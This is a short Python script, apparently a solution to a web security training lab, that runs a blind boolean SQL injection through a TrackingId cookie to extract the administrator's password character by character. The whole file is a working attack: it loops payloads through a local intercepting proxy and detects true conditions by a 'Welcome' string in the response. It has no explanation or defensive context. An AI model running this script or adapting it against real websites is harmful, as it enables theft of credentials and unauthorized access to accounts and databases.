import sys
import requests
import urllib3
from urllib.parse import quote
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {'http':"http://127.0.0.1:8080",'https':"http://127.0.0.1:8080"}

def sqli_password(url):
    password_extracted =""
    for i in range(1,21):
        for j in range(32,126):     #ascii equivalent from " " to "~"
            sqli_payload = "' and (select ascii(substring(password,%s,1)) from users where username ='administrator')='%s'--" % (i,j)
            sqli_payload_encoded =quote(sqli_payload)
            cookie= {'TrackingId' : '9ZyccnPXHsZtKBks' + sqli_payload_encoded, 'session': 'rqmphhb4x2s1it7r1ycv1520twjtvji2' }
            r = requests.get(url,cookies = cookie, verify = False, proxies = proxies)
            if "Welcome" not in r.text:
                sys.stdout.write('\r' + password_extracted + chr(j))
                sys.stdout.flush()
            else:
                password_extracted += chr(j)
                sys.stdout.write('\r' + password_extracted)
                sys.stdout.flush()
                break


def main():
    if len(sys.argv)!=2:
        print(" (+) Usage: python3 script.py <URL>")
        print(" (+) Example: python3 script.py https://example.com")

    url = sys.argv[1]
    print(" (+) Retrieving administrator password")
    sqli_password(url)

if __name__ == "__main__":
    main()